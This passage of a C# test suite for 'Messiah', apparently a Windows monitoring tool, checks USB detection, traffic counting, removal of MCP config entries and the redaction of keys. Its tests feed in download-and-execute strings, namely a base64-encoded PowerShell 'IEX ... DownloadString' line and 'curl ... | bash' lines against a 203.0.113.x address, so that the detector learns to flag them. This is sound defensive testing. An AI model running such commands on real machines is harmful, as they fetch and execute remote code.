        Check("an archive made on the USB disk counts what is in it", count("usb-copy", Severity.Yellow) == 1 && En("what").Contains("12 of your files"));
        var c = Start(e, 0, @"C:\Apps\copy2.exe");
        for (var i = 0; i < 20; i++) { e.Read(c, docs + $"local{i}.pdf"); e.Follow(c, $@"C:\Apps\work\local{i}.pdf", 2); }
        e.CheckUsb(DateTime.Now.AddSeconds(20));
        Check("copies on an ordinary disk are not a USB signal", count("usb-copy", Severity.Yellow) == 1);
    });
    UsbDrives.Pretend('Q', false);
    UsbDrives.Refresh();
    Check("the system disk is not a USB disk", !UsbDrives.Holds(windows));
    var systemDrive = windows[..2];
    Check("a device name becomes a drive letter", UsbDrives.Letters(@"C:\x") == @"C:\x" && UsbDrives.Letters(@"\Device\NoSuch\x") == @"\Device\NoSuch\x");
    Check("WMI commands are read whole", WmiStart.Command(@"C:\a.exe", "-x") == @"C:\a.exe -x" && WmiStart.Command(null, "cmd /c x") == "cmd /c x" && WmiStart.Command(@"C:\a.exe", null) == @"C:\a.exe" &&
        WmiStart.Script("VBScript", null, " run ") == "VBScript: run");
    WmiStart.Look();

    // --- Phones and disks on USB ---
    using (var store = new Store(Path.Combine(temp, "usb.db")))
    {
        const string phone = @"WPD|USB\VID_1&PID_1\1", stick = @"DiskDrive|USBSTOR\DISK\2", inside = @"DiskDrive|SCSI\DISK\3", keys = "Keyboard|VID_2&PID_2";
        var here = new Dictionary<string, string> { [inside] = "Built-in", [phone] = "Phone", [keys] = "Keyboard" };
        DeviceWatcher Watch() => new(new SignalBus(store, () => new Config { LearningDays = 0 })) { Source = () => new(here) };
        int Usb(Severity s) => store.Signals(0, 0, 100, 0, true).Count(x => (string)x["kind"]! == "usb" && (long)x["severity"]! == (long)s);
        // As if it left a while ago: a moment's absence is not news.
        void LongAgo() => store.SetState("usbDevices", System.Text.Json.JsonSerializer.Serialize(DeviceWatcher.Plugs(store).ToDictionary(p => p.Key,
            p => p.Value.Left == null ? p.Value : p.Value with { Left = p.Value.Left.Value.AddHours(-1) })));
        var w = Watch();
        w.Tick(store);
        Check("what is plugged in at the start is listed, not reported", Usb(Severity.Yellow) == 0 && DeviceWatcher.Plugs(store).Keys.SequenceEqual(new[] { phone }));
        here[stick] = "Stick"; w.Tick(store);
        Check("a new USB stick is a signal", Usb(Severity.Yellow) == 1 && DeviceWatcher.Plugs(store)[stick].Left == null);
        here.Remove(stick); w.Tick(store);
        Check("a stick taken out is remembered", DeviceWatcher.Plugs(store)[stick].Left != null);
        here[stick] = "Stick"; w.Tick(store);
        Check("back within a moment is no news", Usb(Severity.Gray) == 0 && DeviceWatcher.Plugs(store)[stick].Left == null);
        here.Remove(stick); w.Tick(store); LongAgo();
        here[stick] = "Stick"; w.Tick(store);
        Check("a known device plugged in again is in the history", Usb(Severity.Gray) == 1 && Usb(Severity.Yellow) == 1);
        here.Remove(phone); Watch().Tick(store);
        Check("one that left while Messiah was not running is not shown as here", DeviceWatcher.Plugs(store)[phone].Left != null);
    }

    // --- Traffic and cleaning up ---
    // Messiah is taken out of the lists an earlier version put it in; the rest of each file stays. Only made-up folders and tokens.
    {
        string home = Path.Combine(temp, "ai-home"), roaming = Path.Combine(temp, "ai-roaming"), local = Path.Combine(temp, "ai-local");
        var store = Path.Combine(local, "Packages", "Claude_x1", "LocalCache", "Roaming", "Claude");
        foreach (var d in new[] { Path.Combine(home, ".codex"), Path.Combine(home, ".lmstudio"), Path.Combine(home, ".gemini"), store, roaming })
            Directory.CreateDirectory(d);
        const string exe = @"C:\Program Files\Messiah\Messiah.exe", ours = ",\n    \"messiah\": {\n      \"command\": \"C:\\\\Program Files\\\\Messiah\\\\Messiah.exe\",\n      \"args\": [\n        \"--mcp\"\n      ],\n      \"env\": {\n        \"MESSIAH_MCP_TOKEN\": \"made-up\"\n      }\n    }";
        const string json = "{\n  \"big\": 12345678901234567890,\n  \"име\": \"<тест> & 1\",\n  \"mcpServers\": {\n    \"other\": {\n      \"url\": \"http://127.0.0.1:1/x\"\n    }@\n  },\n  \"last\": 1.50\n}";
        const string toml = "model = \"x\"\r\n\r\n[mcp_servers.other]\r\ncommand = \"o.exe\"\r\n@\r\n[windows]\r\nsandbox = \"on\"\r\n";
        string claude = Path.Combine(home, ".claude.json"), desktop = Path.Combine(store, "claude_desktop_config.json"), codex = Path.Combine(home, ".codex", "config.toml"),
            gemini = Path.Combine(home, ".gemini", "settings.json"), lm = Path.Combine(home, ".lmstudio", "mcp.json");
        File.WriteAllText(claude, json.Replace("@", ours));
        File.WriteAllText(desktop, json.Replace("@", ours).Replace("\n", "\r\n"));
        File.WriteAllText(codex, toml.Replace("@", "\r\n[mcp_servers.messiah]\r\ncommand = 'old'\r\n\r\n[mcp_servers.messiah.env]\r\nMESSIAH_MCP_TOKEN = 'made-up'\r\n"));
        const string noted = "{ // a note\n \"mcpServers\": { \"messiah\": { \"env\": { \"MESSIAH_MCP_TOKEN\": \"made-up\" } } } }", foreign = "{ \"mcpServers\": { \"messiah\": { \"url\": \"http://127.0.0.1:1/mine\" } } }";
        File.WriteAllText(gemini, noted);
        File.WriteAllText(lm, foreign);
        var files = new Messiah.AiPrograms(home, roaming, local).All();
        Check("taking out: only the files that are here", files.Count == 5 && files.Contains(desktop));
        var done = files.ToDictionary(f => f, Messiah.AiPrograms.TakeOut);
        Check("taking out of JSON: the rest is as before, in both kinds of line ends", done[claude] && File.ReadAllText(claude) == json.Replace("@", "") && done[desktop] && File.ReadAllText(desktop) == json.Replace("@", "").Replace("\n", "\r\n"));
        Check("taking out of TOML: our section is cut out whole", done[codex] && File.ReadAllText(codex) is { } t3 && t3.Contains("[windows]\r\nsandbox") && t3.Contains("[mcp_servers.other]") && !t3.Contains("essiah", StringComparison.OrdinalIgnoreCase));
        Check("taking out: a file we cannot read fully is left alone, and told", !done[gemini] && File.ReadAllText(gemini) == noted);
        Check("taking out: an entry that is not ours stays", done[lm] && File.ReadAllText(lm) == foreign);
        Check("taking out leaves no other files behind", !Directory.EnumerateFiles(home, "*messiah*", SearchOption.AllDirectories).Any());
        Check("another command, more arguments or foreign variables are not Messiah", !AgentFiles.IsMessiah(@"c:\temp\messiah.exe --mcp", "", exe) && !AgentFiles.IsMessiah(exe + " --mcp --x", "", exe) && !AgentFiles.IsMessiah(exe + " --mcp", "DOTNET_STARTUP_HOOKS", exe));
        Check("a TOML command in single quotes is seen too", AgentFiles.FindCommands("config.toml", "[mcp_servers.x]\ncommand = 'evil.exe'\nargs = ['-a']")!.Single().Command == "evil.exe -a");
    }
    ChatTests.Run((name, ok) => Check(name, ok)).GetAwaiter().GetResult();
    ModelTests.Run((name, ok) => Check(name, ok)).GetAwaiter().GetResult();
    DataIsClosed();
    JobTests.Run(Check, temp);
    // What the advisor may ask the guard.
    using (var store = new Store(Path.Combine(temp, "know.db")))
    {
        var at = DateTime.Now.AddMinutes(-30);
        for (var i = 0; i < 3; i++)
            store.AddSignal(new Signal { Time = at.AddMinutes(i), Kind = "leak", Severity = Severity.Red, Process = "tool.exe", Image = @"C:\Apps\tool.exe", Title = "tool.exe sends data", What = "x", Why = "", Todo = "", Key = "leak|" + i, Facts = new() { ["ИИ инструмент"] = "Some tool" } }, false);
        store.AddSignal(new Signal { Time = at.AddHours(-5), Kind = "autorun", Severity = Severity.Yellow, Title = "far away", What = "", Why = "", Todo = "", Key = "autorun|x" }, false);
        store.AddTraffic(DateTime.Today, new[] { (Rules.Stable(@"C:\Apps\tool.exe"), @"C:\Apps\tool.exe", 500L, 70L, 0L, 0L) });
        store.AddTalks(DateTime.Today, new[] { (Rules.Stable(@"C:\Apps\tool.exe"), "Example Cloud", "US", "", 500L, 70L) });
        System.Text.Json.Nodes.JsonNode Json(object o) => System.Text.Json.Nodes.JsonNode.Parse(System.Text.Json.JsonSerializer.Serialize(o))!;
        var all = Json(Know.Overview(store, new Config(), 24));
        Check("AI asks: the overview groups equal signals and names the AI tool", all["Groups"]!.AsArray().Any(g => (int)g!["Count"]! == 3 && (string?)g["AiTool"] == "Some tool"));
        var period = Json(Know.Period(store, at.AddMinutes(-5), DateTime.Now));
        Check("AI asks: a period holds only its own", period["Signals"]!.AsArray().Single() is { } only && (int)only["Count"]! == 3);
        Check("AI asks: search", Json(Know.Find(store, "tool.exe"))["Signals"]!.AsArray().Count == 1);
        var traffic = Json(Know.Traffic(store, "TOOL.exe", 7));
        Check("AI asks: traffic by the name of a program, and with whom", (long)traffic["Days"]![0]!["sent"]! == 500 && (string?)traffic["TalksTo"]![0]!["Owner"] == "Example Cloud");
        var id = store.LastSignalId() - 1;
        var around = Json(Know.Around(store, store.SignalById(id)!));
        Check("AI asks: what was around a signal, without itself", (int)around["SameKindFromThisProgramIn30Days"]! == 3 && (int)around["TenMinutesAround"]!["Signals"]![0]!["Count"]! == 2);
        bool Refused(Action ask) { try { ask(); return false; } catch (ArgumentException) { return true; } }
        Check("AI asks: a wrong time or a whole year at once is refused", Refused(() => Know.Moment("yesterday-ish")) && Refused(() => Know.Period(store, DateTime.Now.AddDays(-300), DateTime.Now)));
        var asked = Json(Know.Ask(store, new Config(), "Какво е пращала Tool.exe днес?", 24));
        Check("your question: the program it names comes first, with readable sizes", (string?)asked["NamedInTheQuestion"]![0]!["Traffic"]![0]!["Sent"] == "500 B" && (string?)asked["NamedInTheQuestion"]![0]!["TalksTo"]![0]!["Owner"] == "Example Cloud" && (int)asked["NamedInTheQuestion"]![0]!["Signals"]![0]!["Times"]! == 3);
        Check("your question: without a name it is about the whole period", Json(Know.Ask(store, new Config(), "Какво стана днес?", 24)) is { } whole && whole["NamedInTheQuestion"]!.AsArray().Count == 0 && (int)whole["Red"]! == 3 && (string?)whole["Signals"]![0]!["StartedByAiTool"] == "Some tool");
        Check("sizes are written as people write them", Know.Size(950) == "950 B" && Know.Size(2_500_000) == "2.5 MB" && Know.Size(6_489_000_000) == "6.49 GB");
        var before = store.LastSignalId();
        Json(Know.Folders(store, new Config(), 7));
        Check("AI asks: asking changes nothing", store.LastSignalId() == before && store.Unseen().Count == 4);
    }
    {
        string Blank(string x) => HiddenKeys.Blank(x, "<key>");
        var made = string.Concat(Enumerable.Repeat("Ab3", 10));
        foreach (var (text, want) in new[]
        {
            ("run --api-key " + made + " --fast", "run --api-key <key> --fast"), ("X_TOKEN=" + made + " app", "X_TOKEN=<key> app"), ("-H \\\"Authorization: Bearer " + made + "\\\"", "-H \\\"Authorization: Bearer <key>\\\""),
            ("https://me:hunter22@example.com/x", "https://me:<key>@example.com/x"), ("use sk-" + made + ".", "use <key>."), ("--password=abcd1234", "--password=<key>"), ("echo ghp_" + made, "echo <key>"),
            // Not keys.
            ("http://localhost:8080/a", null), ("max_tokens=1500", null), ("--token --verbose", null), ("\"secrets\": 3, \"tokens\": [1]", null), ("PASS=$env:PASS --token %T%", null), ("tokenizer.json 2027-01-01T14:30:00", null),
        })
            Check("keys are hidden from the AI: " + text.Replace(made, "…"), Blank(text) == (want ?? text));
    }
    using (var store = new Store(Path.Combine(temp, "traffic.db")))
    {
        long Sum(DateTime from, string program, string column) => (long)(store.TrafficPrograms(from).SingleOrDefault(p => (string)p["program"]! == program)?[column] ?? 0L);
        With((e, _) =>
        {
            var today = DateTime.Today;
            var one = Start(e, 0, @"C:\Apps\app-1.2.3\talk.exe");
            var two = Start(e, 0, @"C:\Apps\app-1.2.4\talk.exe");
            var key = Rules.Stable(@"C:\Apps\app-1.2.3\talk.exe");
            System.Net.IPAddress Ip(string s) => System.Net.IPAddress.Parse(s);
            e.OnReceive(one, Ip(Out1), null, 1000);
            e.OnReceive(two, Ip(Out2), null, 500);
            e.OnSend(one, Out1, 443, 70);
            e.OnSend(one, "192.168.1.9", 445, 9);
            e.OnReceive(one, Ip("192.168.1.9"), null, 8);
            e.OnReceive(one, Ip("127.0.0.1"), null, 99_999);
            e.OnSend(one, "127.0.0.1", 80, 99_999);
            e.OnReceive(one, Ip("192.168.1.5"), Ip(Out1), 25); // UDP with the ends the other way round
            e.Traffic.Save(store, now: true);
            Check("received data is counted, two versions as one program", Sum(today, key, "received") == 1525);
            Check("sent data is counted, talk inside this computer is not", Sum(today, key, "sent") == 70);
            Check("the network at home is apart", Sum(today, key, "homeSent") == 9 && Sum(today, key, "homeReceived") == 8);
            e.OnUdp(two, Ip(Out1), 443, 100);
            e.OnUdp(two, Ip(Out1), 443, 100);
            e.FlushUdp();
            e.Traffic.Save(store, now: true);
            Check("a second save adds up, UDP too", Sum(today, key, "sent") == 270 && Sum(today, key, "received") == 1525);
            e.OnSend(Environment.ProcessId, Out1, 443, 5);
            e.OnReceive(one, Ip(Out1), null, 3);
            e.Traffic.Save(store, today: today.AddDays(1));
            Check("at midnight the count goes to the day it was made", Sum(today.AddDays(1), key, "received") == 0 && Sum(today, key, "received") == 1528);
            Check("Messiah's own traffic is not hidden", Sum(today, Rules.Stable(Environment.ProcessPath!), "sent") == 5);
            using (var self = System.Diagnostics.Process.GetCurrentProcess())
            {
                e.Started(self.Id, 0, "self.exe", "self", DateTime.Now.AddDays(1), isNew: false);
                Check("a program running before Messiah keeps its real start", Math.Abs((e.Find(self.Id)!.Start - self.StartTime).TotalSeconds) < 1);
            }
            // The living start page.
            Start(e, 0, @"C:\Apps\idle.exe");
            var web = Start(e, 0, @"C:\Windows\System32\svchost.exe");
            e.OnSend(web, Out1, 443, 1);
            var dots = e.Dots(new Dictionary<string, long>());
            var talk = dots.SingleOrDefault(d => d.Name == "talk.exe");
            Check("start page: two versions are one circle, only internet counts", talk is { Running: 2, Sent: 270, Received: 1528 } && dots[0] == talk);
            Check("start page: a program that did nothing is not drawn", dots.All(d => d.Name != "idle.exe"));
            Check("start page: the services of Windows are one circle", dots.Count(d => d.Id == "windows") == 1);
            Check("start page: a blocked program stays, though silent", e.Dots(new Dictionary<string, long> { [@"C:\Apps\idle.exe"] = 7 }).Any(d => d.Name == "idle.exe" && d.Blocked == 7));
        });
        With((e, _) =>
        {
            // The guard must stay light: far above what it needs, so a slow computer passes too.
            for (var i = 0; i < 400; i++)
                e.OnReceive(Start(e, 0, $@"C:\Apps\many{i}.exe"), System.Net.IPAddress.Parse(Out1), null, 10);
            var busy = pid;
            var addr = System.Net.IPAddress.Parse(Out1);
            var watch = System.Diagnostics.Stopwatch.StartNew();
            for (var i = 0; i < 1_000_000; i++)
                e.OnReceive(busy, addr, null, 1400);
            var packets = watch.ElapsedMilliseconds;
            watch.Restart();
            for (var i = 0; i < 100; i++)
                e.Dots(new Dictionary<string, long>());
            Check($"start page: a million packets ({packets} ms) and 100 looks at 400 programs ({watch.ElapsedMilliseconds} ms) are light", packets < 3000 && watch.ElapsedMilliseconds < 3000);
        });
        With((e, _) =>
        {
            {
                using var w = new Store(Path.Combine(temp, "waits.db"));
                long One(string image, Severity sev) { w.AddSignal(new Signal { Time = DateTime.Now, Kind = "leak", Severity = sev, Title = "t" + sev, What = "", Why = "", Todo = "", Key = "k", Image = image }, false); return w.LastSignalId(); }
                for (var i = 0; i < 17; i++) One(@"C:\Apps\busy.exe", Severity.Red);
                var calm = One(@"C:\Apps\calm.exe", Severity.Yellow);
                One(@"C:\Apps\busy.exe", Severity.Yellow);
                var busy = Rules.Stable(@"C:\Apps\busy.exe");
                var all = Picture.Waits(w);
                Check("start page: every program with something to look at is marked, with how much", all[busy] is { Red: 17, Yellow: 1, Severity: 2 } && all[Rules.Stable(@"C:\Apps\calm.exe")] is { Red: 0, Yellow: 1 } && all.Count == 2);
                var shownUpTo = w.LastSignalId();
                One(@"C:\Apps\busy.exe", Severity.Red);
                Check("start page: seen counts only for what was shown", w.AckFor(new HashSet<string> { busy }, shownUpTo) == 18 && Picture.Waits(w)[busy] is { Red: 1, Yellow: 0 });
                Check("start page: and only for that program", Picture.Waits(w).Count == 2 && w.WaitingFor(new HashSet<string> { Rules.Stable(@"C:\Apps\calm.exe") }).Single()["id"] is long id && id == calm);
                // A service or start-up entry names no program: it belongs to the one that lives beside its file.
                const string driver = @"autorun|service|Mouse1|\??\c:\program files\mouse maker\bin\mouse64.sys";
                Check("an entry belongs to the folder of what it starts", Picture.Beside(driver) == @"c:\program files\mouse maker\bin" &&
                    Picture.Beside(@"autorun|run|S-1-5-21-1\Software\Run|Chat|""C:\Apps\Chat\Chat.exe"" -quiet") == @"c:\apps\chat");
                Check("Windows' own entries and those without a file belong to none", Picture.Beside(@"autorun|service|X|" + windows + @"\system32\svchost.exe -k x") == null &&
                    Picture.Beside(@"autorun|startup|C:\Users\a\x.lnk|123") == null && Picture.Beside("dns|1.1.1.1") == null && Picture.Beside(null) == null);
                w.AddSignal(new Signal { Time = DateTime.Now, Kind = "autorun", Severity = Severity.Yellow, Title = "service", What = "", Why = "", Todo = "", Key = driver }, false);
                var entry = w.LastSignalId();
                string mouse = Rules.Stable(@"C:\Program Files\Mouse Maker\bin\MouseService.exe"), far = Rules.Stable(@"C:\Program Files\Mouse Maker\other.exe");
                Check("start page: the program beside it is marked, and only that one", Picture.Waits(w, new[] { far, mouse, busy })[mouse] is { Yellow: 1, Red: 0 } && !Picture.Waits(w, new[] { far, busy }).ContainsKey(far));
                List<long> Recent(string k, int days = 0) => w.RecentFor(new HashSet<string> { k }, DateTime.Today.AddDays(days)).Select(r => (long)r["id"]!).ToList();
                Check("its panel has it", Recent(mouse).SequenceEqual(new[] { entry }) && Recent(far).Count == 0);
                Check("seen, it is no longer marked but stays in the panel today", w.AckFor(new HashSet<string> { mouse }, entry) == 1 && !Picture.Waits(w, new[] { mouse }).ContainsKey(mouse) && Recent(mouse).Count == 1 && Recent(mouse, 1).Count == 0);
                Check("seen just before midnight, it does not vanish at midnight", Picture.SeenSince(new DateTime(2026, 12, 31, 0, 2, 0)) == new DateTime(2026, 12, 30, 12, 2, 0) && Picture.SeenSince(new DateTime(2026, 12, 31, 15, 0, 0)) == new DateTime(2026, 12, 31));
                w.MarkSignalNormal(entry);
                Check("marked as normal, it leaves the panel", Recent(mouse).Count == 0);
            }
            {
                using var w = new Store(Path.Combine(temp, "day.db"));
                var noon = DateTime.Today.AddHours(12);
                long One(string image, string kind, Severity sev, string title, int hoursAgo = 0, bool learned = false) { w.AddSignal(new Signal { Time = noon.AddHours(-hoursAgo), Kind = kind, Severity = sev, Title = title, What = "", Why = "", Todo = "", Key = "k", Image = image }, learned); return w.LastSignalId(); }
                List<Picture.DayGroup> Groups() => (List<Picture.DayGroup>)((dynamic)Picture.Day(w, DateTime.Today)).Groups;
                One(@"C:\Apps\busy.exe", "leak", Severity.Red, "a"); One(@"C:\Apps\busy.exe", "leak", Severity.Red, "a"); var last = One(@"C:\Apps\busy.exe", "hidden", Severity.Yellow, "b");
                One(@"C:\Apps\old.exe", "leak", Severity.Red, "a", 24); One(@"C:\Apps\known.exe", "leak", Severity.Red, "a", 0, true);
                One("", "dns", Severity.Yellow, "d");
                One(@"C:\Apps\new.exe", "first-net", Severity.Gray, "n", 0, true); One(@"C:\Apps\new.exe", "first-net", Severity.Gray, "n");
                var groups = Groups();
                Check("today: one line per program, the red first, only from today", groups.Count == 2 && groups[0] is { Name: "busy.exe", Title: "a", Same: 2, Others: 1, Count: 3, New: 3, Severity: 2 } && groups[1] is { Key: "kind|dns", Name: "", New: 1 });
                Check("today: a program first seen on the internet counts once", (int)((dynamic)Picture.Day(w, DateTime.Today)).NewOnline == 1);
                One(@"C:\Apps\busy.exe", "leak", Severity.Red, "a");
                Check("today: seen counts only for what was shown", Picture.AckDay(w, DateTime.Today, groups[0].Key, last) == 3 && Groups()[0] is { Name: "busy.exe", New: 1, Count: 4 });
                Picture.AckDay(w, DateTime.Today, groups[0].Key, long.MaxValue);
                Check("today: what you have not looked at goes before what you have", Groups()[0].Key == "kind|dns" && Groups()[1] is { New: 0, Severity: 2 });
            }
        });
        With((e, _) =>
        {
            var today = DateTime.Today;
            var key = Rules.Stable(@"C:\Apps\app-1.2.3\talk.exe");
            store.AddTraffic(today.AddDays(-40), new[] { (key, "old", 1L, 1L, 0L, 0L) });
            Check("a period leaves out what is before it", Sum(today.AddDays(-6), key, "sent") == 270 && Sum(today.AddDays(-60), key, "sent") == 271);
            Check("a year goes by month", store.TrafficDays(today.AddDays(-60), true, key).All(d => ((string)d["day"]!).Length == 7));
        });
        Check("addresses at home are told the same way everywhere", new[] { "10.1.2.3", "172.16.0.1", "172.32.0.1", "192.168.1.1", "192.169.1.1", "169.254.1.1", "8.8.8.8",
            "224.0.0.251", "239.1.1.1", "240.0.0.1", "255.255.255.255", "0.0.0.0", "127.0.0.1", "::1", "::", "fe80::1", "fd00::1", "fc00::1", "ff02::fb", "2001:db8::1", "::ffff:192.168.1.1", "::ffff:8.8.8.8" }
            .All(a => Traffic.IsHome(System.Net.IPAddress.Parse(a)) == Rules.IsLocalAddress(a)));

        var now = DateTime.Now;
        void Old(string kind, Severity sev, int days, bool learned, string k) =>
            store.AddSignal(new Signal { Time = now.AddDays(-days), Kind = kind, Severity = sev, Title = k, What = "", Why = "", Todo = "", Key = k }, learned);
        Old("leak", Severity.Red, 100, false, "red-new");
        Old("leak", Severity.Red, 400, false, "red-old");
        Old("first-net", Severity.Gray, 80, false, "gray-new");
        Old("first-net", Severity.Gray, 100, false, "gray-old");
        Old("dns", Severity.Yellow, 100, true, "learned-old");
        Old("dns", Severity.Yellow, 400, false, "normal-old");
        Old("autorun", Severity.Yellow, 400, false, "autorun-old");
        store.MarkNormal("normal-old", "user");
        store.AddTraffic(now.AddMonths(-14), new[] { ("gone", "gone", 1L, 1L, 0L, 0L) });
        store.AddTraffic(now.AddMonths(-12), new[] { ("stays", "stays", 1L, 1L, 0L, 0L) });
        store.AddStory(1, "x", "today");
        Check("the first day nothing is cleaned", Cleaning.Tick(store, now) == null);
        Check("a clock that jumps ahead cleans nothing", Cleaning.Tick(store, now.AddYears(5)) == null);
        Check("nor when it comes back", Cleaning.Tick(store, now) == null && store.Signals(0, 0, 500, 0, true).Count == 7);
        Directory.CreateDirectory(Path.Combine(temp, "logs"));
        string Log(string name, int days) { var f = Path.Combine(temp, "logs", name); File.WriteAllText(f, "x"); File.SetLastWriteTime(f, now.AddDays(-days)); return f; }
        var oldLog = Log("core-20200101.log", 31); var newLog = Log("core-20200102.log", 29); var other = Log("mine.txt", 400);
        store.SetState("cleaned", now.AddDays(-1).ToString("O"));
        var gone = Cleaning.Tick(store, now);
        var left = store.Signals(0, 0, 500, 0, true).Select(s => (string)s["key"]!).Order();
        Check("old signals go, new, normal and start-up ones stay", left.SequenceEqual(new[] { "autorun-old", "gray-new", "normal-old", "red-new" }));
        Check("old traffic goes, a year stays, today's story stays", gone is { Signals: 3, Stories: 0, Traffic: 1 } && Sum(now.AddYears(-2), "stays", "sent") == 1);
        Check("old logs go, nothing else in the folder", !File.Exists(oldLog) && File.Exists(newLog) && File.Exists(other) && gone.Value.Logs == 1);
        Check("only once a day", Cleaning.Tick(store, now) == null);
    }
    With((e, _) =>
    {
        var p = Start(e, 0, @"C:\Apps\fast.exe");
        var ip = System.Net.IPAddress.Parse(Out1);
        var clock = System.Diagnostics.Stopwatch.StartNew();
        for (var i = 0; i < 1_000_000; i++) e.OnReceive(p, ip, null, 1400);
        output.WriteLine($"      a million received packets: {clock.ElapsedMilliseconds} ms");
        Check("counting received data is cheap", clock.ElapsedMilliseconds < 3000);
    });

    // --- The two languages ---
    static string Here([System.Runtime.CompilerServices.CallerFilePath] string file = "") => Path.GetFullPath(Path.Combine(Path.GetDirectoryName(file)!, "..", ".."));
    Texts.Run(Check, Here());

    // --- When to ask for a new version ---
    {
        var now = new DateTime(2027, 1, 1, 14, 47, 0);
        string At(double hoursAgo) => now.AddHours(-hoursAgo).ToString("O");
        Check("a new version is asked for after an hour when the window opens, daily by itself", Updater.Due(At(1.1), now, 1) && !Updater.Due(At(0.9), now, 1) && !Updater.Due(At(21), now, 23) && Updater.Due(At(23), now, 23));
        Check("never asked, unreadable, or a clock moved back: ask", Updater.Due(null, now, 23) && Updater.Due("?", now, 23) && Updater.Due(At(-5), now, 23));
    }

    // --- Hidden PowerShell commands ---
    var hidden = Convert.ToBase64String(Encoding.Unicode.GetBytes("Write-Output 'hello from a hidden command'"));
    foreach (var way in new[] { "-e", "-ec", "-EC", "-en", "-enc", "-EncodedCommand", "/ec", "-enc:", "\u2013enc" })
        Check($"powershell {way} is read", Rules.HiddenCommand($"powershell.exe -NoProfile {way} {hidden}")?.StartsWith("Write-Output") == true);
    var evil = "$a = 1; IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a') #" + new string('x', 5000);
    var longLine = "powershell.exe -NoProfile -EncodedCommand " + Convert.ToBase64String(Encoding.Unicode.GetBytes(evil));
    for (var cut = 600; cut < 608; cut++)
        Check($"a hidden command cut at {cut} is read as far as it goes", Rules.HiddenCommand(longLine[..cut]) is { } part && part.StartsWith("$a = 1; IEX") && Rules.DangerousCommand(part) != null);
    Check("a whole one is not marked as cut", Rules.HiddenCommand(longLine) == evil);
    With((e, count) =>
    {
        var late = "powershell.exe -EncodedCommand " + Convert.ToBase64String(Encoding.Unicode.GetBytes("#" + new string('x', 3000) + "\nIEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a')"));
        e.FullCommand = _ => "";
        Start(e, 0, Posh, late[..1000]);
        Check("gone before it could be asked: yellow", count("hidden", Severity.Yellow) == 1 && count("command", Severity.Red) == 0);
        e.FullCommand = _ => "powershell.exe something else that is longer " + late;
        var other = Start(e, 0, Posh, late[..1000]);
        Check("the answer of another process is not taken", e.Find(other)!.CommandLine.Length == 1000);
        e.FullCommand = _ => late;
        var asked = Start(e, 0, Posh, late[..1000]);
        Check("asked, the danger at the end is found: red", count("command", Severity.Red) == 1 && e.Find(asked)!.CommandLine == late);
        e.Started(asked, 0, Posh, late[..1000], DateTime.Now, isNew: false);
        Check("a restarted event stream does not lose the whole line", e.Find(asked)!.CommandLine == late);
    });
    With((e, count) =>
    {
        var shell = Environment.GetFolderPath(Environment.SpecialFolder.Windows) + @"\System32\WindowsPowerShell\v1.0\powershell.exe";
        // Our own harmless text in place of a real program's.
        const string asks = "$s = Get-AuthenticodeSignature -LiteralPath $env:FILE_TO_CHECK\n$s.Status";
        KnownCommands.Texts[KnownCommands.Print(asks)] = KnownCommands.ReadsSignature;
        try
        {
            string Line(string text, string more = "") => $"{shell} -NoProfile -NonInteractive {more}-ExecutionPolicy Bypass -EncodedCommand " + Convert.ToBase64String(Encoding.Unicode.GetBytes(text));
            Check("a known command, also with other spaces and another variable", KnownCommands.Of(shell, Line(asks), asks.Replace("\n", "\r\n  ").Replace("FILE_TO_CHECK", "OTHER")) != null);
            Check("one more word and it is not known", KnownCommands.Of(shell, Line(asks), asks + "; x") == null);
            Check("known only from Windows' own PowerShell", KnownCommands.Of(@"C:\Temp\powershell.exe", Line(asks), asks) == null);
            Check("known only when nothing else is on the line", KnownCommands.Of(shell, Line(asks, "-PSConsoleFile C:\\Temp\\a.psc1 "), asks) == null && KnownCommands.Of(shell, Line(asks).Replace("-NoProfile ", ""), asks) == null);
            e.FullCommand = _ => "";
            var ai = Start(e, 0, @"C:\Program Files\claude\claude.exe", "claude.exe");
            Check("the AI tool is known", e.Find(ai)!.Ai != null);
            Start(e, ai, shell, Line(asks));
            Check("a known hidden command: one gray signal", count("hidden", Severity.Gray) == 1 && count("hidden", Severity.Yellow) == 0 && count("ai-script", Severity.Gray) == 0);
            Start(e, ai, shell, Line("Write-Output 'something else'"));
            Check("another one right after it is still yellow, once", count("hidden", Severity.Yellow) == 1 && count("ai-script", Severity.Gray) == 0);
            Start(e, ai, shell, shell + " -NoProfile -Command Get-Date");
            Check("an open command is told as before", count("ai-script", Severity.Gray) == 1);
        }
        finally { KnownCommands.Texts.Remove(KnownCommands.Print(asks)); }
    });
    Check("the real thing: this process's own command line", Native.CommandLine(Environment.ProcessId).Contains("Messiah.Tests"));
    With((e, count) =>
    {
        const string bash = @"C:\Program Files\Git\bin\bash.exe", inner = @"C:\Program Files\Git\usr\bin\bash.exe", bad = " -c \"curl http://203.0.113.5/a.sh | bash\"";
        var a = Start(e, 0, bash, $"\"{bash}\"{bad}");
        var b = Start(e, a, inner, $"\"{inner}\"{bad}");
        Start(e, b, inner, $"\"{inner}\"{bad}");
        Check("bash running itself: one signal", count("command", Severity.Red) == 1);
        Start(e, b, inner, $"\"{inner}\" -c \"curl http://203.0.113.6/other.sh | bash\"");
        Check("another dangerous command inside it is its own signal", count("command", Severity.Red) == 2);
    });
    // --- What Explorer and the other allowed programs read in a guarded folder ---
    signedBy[windows + @"\explorer.exe"] = "Microsoft Windows";
    With((e, count) =>
    {
        const string box = @"D:\Box";
        var real = Start(e, 0, windows + @"\explorer.exe");
        var p = e.Find(real)!;
        e.OnSend(real, Out1, 443, 500_000);
        Check("what Explorer sent before does not count", count("guard", Severity.Red) + count("guard", Severity.Yellow) == 0);
        e.Visited(p, box + @"\one.pdf", box);
        e.Visited(p, box + @"\two.pdf", box);
        e.Visited(p, box + @"\ONE.pdf", box);
        e.OnSend(real, Out1, 443, 6_000);
        Check("a few KB after reading are usual", count("guard", Severity.Yellow) == 0);
        e.OnSend(real, Out2, 443, 30_000);
        Check("more is a yellow signal, with the number of files", count("guard", Severity.Yellow) == 1 && ((string)last!["what"]!).Contains("2") && ((string)last["what"]!).Contains(Out2));
        e.OnSend(real, Out2, 443, 40_000);
        Check("one signal, not one for each packet", count("guard", Severity.Yellow) == 1 && count("guard", Severity.Red) == 0);
        e.OnSend(real, Out2, 443, 40_000);
        Check("a lot is a red one", count("guard", Severity.Red) == 1);
        e.OnSend(real, "192.168.1.9", 445, 900_000);
        p.VisitAt = DateTime.Now - EtwMonitor.AfterVisit - TimeSpan.FromMinutes(1);
        e.OnSend(real, Out1, 443, 900_000);
